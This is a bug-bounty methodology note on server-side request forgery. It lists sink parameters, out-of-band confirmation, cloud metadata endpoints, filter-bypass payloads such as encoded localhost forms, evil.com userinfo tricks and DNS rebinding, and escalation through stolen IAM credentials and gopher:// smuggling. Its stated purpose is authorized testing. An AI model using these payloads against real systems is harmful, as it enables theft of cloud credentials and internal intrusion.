# SSRF Deep Dive — find the sink, bypass the filter, escalate to crit

SSRF against cloud infra is one of the fastest routes to Critical (IAM creds → account
takeover). Payloads: [`../Payloads/ssrf.txt`](../Payloads/ssrf.txt). Chain:
[`../exploit_chains/ssrf_to_rce.md`](../exploit_chains/ssrf_to_rce.md). Authorized targets only.

## Step 1 — find the sink
Anywhere the server fetches a URL you influence:
- Params: `url` `uri` `path` `dest` `redirect` `return` `src` `source` `target`
  `callback` `webhook` `fetch` `proxy` `image` `img` `load` `preview` `file` `host`
  `port` `to` `feed` `import` `domain` `continue` `next` `data` `reference`.
- Features: webhooks, "import from URL", avatar/image-by-URL, PDF/HTML renderers
  (wkhtmltopdf, Headless Chrome, Prince), link unfurling/preview, RSS/XML importers,
  SSO metadata URLs, file converters, health-check/uptime config, SSRF-via-XXE
  (`xxe.txt`), SSRF-via-ESI (`ssi_esi.txt`), PDF-generator JS.

## Step 2 — confirm with OOB (always first)
Point it at your interactsh/Collaborator. A **DNS** callback proves the name
resolved; an **HTTP** callback proves a full fetch. No callback on a blind sink =
not confirmed. Make blind visible: **redirect loops** (2025 technique), error/timing
differences, or a second-order fetch that reflects somewhere.

## Step 3 — reach internal / cloud (the impact)
- **AWS metadata** `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  (IMDSv1). IMDSv2 needs a PUT-token header → usually not reachable by plain SSRF.
  The **Capital One** breach was exactly this read.
- **GCP** `http://metadata.google.internal/computeMetadata/v1/` (+`Metadata-Flavor: Google`).
- **Azure** `http://169.254.169.254/metadata/instance?api-version=...` (+`Metadata: true`).
- **Internal services:** Redis(6379, via gopher), Elastic(9200), Docker(2375),
  k8s kubelet(10250)/API(8001|6443), admin panels on localhost, `.internal` hosts.

## Step 4 — beat the filter (parser differential — the 2017 Orange Tsai idea)
The validator and the HTTP client disagree on the host. Cycle:
```
http://127.1  http://2130706433  http://0x7f000001  http://0177.0.0.1   # alt IP encodings
http://[::1]  http://[::ffff:127.0.0.1]                                  # IPv6
http://localtest.me  http://127.0.0.1.nip.io                             # DNS to internal
http://evil.com@127.0.0.1   http://127.0.0.1#@evil.com                   # userinfo/fragment
http://target.com\@internal   http://①②⑦.0.0.1                          # unicode/confusion
redirect: your host 302 → 169.254.169.254                                # follow-redirect bypass
DNS rebinding: TTL 0, flip allowed-IP ↔ 127.0.0.1 between check and fetch
```

## Step 5 — escalate
- **Credential theft** → use leaked IAM keys (`aws sts get-caller-identity`, then S3/
  Lambda/EC2) — demonstrate scope, don't exfiltrate real data.
- **Protocol smuggling:** `gopher://` to craft raw Redis/HTTP/SMTP requests →
  authenticated internal actions / RCE. `dict://` to probe. `file://` to read files.
- **Internal pivoting:** reach admin APIs, internal dashboards, k8s.
- **Chain:** SSRF → metadata → cloud account; SSRF → internal webhook → RCE.

## Reporting
Provide the OOB evidence (your listener log), the exact param, the internal/metadata
response (redact real secrets — show enough to prove access), and the impact tier.
Pure DNS-only SSRF with no internal reach is usually Medium at best — push for the
read.
